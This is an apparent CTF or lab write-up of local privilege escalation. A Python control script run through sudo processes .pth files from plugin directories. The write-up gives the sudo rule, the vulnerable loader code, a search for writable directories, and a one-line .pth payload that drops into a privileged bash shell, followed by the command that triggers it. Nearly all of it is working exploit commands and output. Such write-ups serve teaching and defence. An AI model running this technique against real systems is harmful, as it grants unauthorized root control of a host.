# Python .pth execution through a sudo-allowed plugin loader

## Identify the privileged Python entry point

`sudo -l` showed that the current user could invoke a specific Python 3.10 control script as root with arbitrary arguments:

```text
User USER may run the following commands on HOST:
    (root) NOPASSWD: /usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py *
```

Read the script and the plugin directory it initializes. The observed loader added each plugin subdirectory with `site.addsitedir()`:

```python
# make plugins importable
for path in PLUGINS_DIR.iterdir():
    if path.is_dir():
        site.addsitedir(str(path))
```

The writable-directory check identified `plugins/dev`:

```bash
find /opt/tools/mlflow_ctl/ -type d -writable
```

```text
/opt/tools/mlflow_ctl/plugins/dev
```

Python's `site.addsitedir()` processes `.pth` files in the added directory. A line beginning with `import` executes during that processing, before the selected control-script action.

## Place the .pth file and invoke the allowed script

The observed payload replaced the root Python process with a preserved-privilege Bash shell:

```bash
echo 'import os; os.execl("/bin/bash", "bash", "-p")' > /opt/tools/mlflow_ctl/plugins/dev/exploit.pth
sudo -u root /usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py backup-models
```

```text
root@HOST:/opt/tools/mlflow_ctl#
```

The root prompt after the allowed command confirmed execution through plugin-directory processing. The trigger was the privileged script's `site.addsitedir()` call.
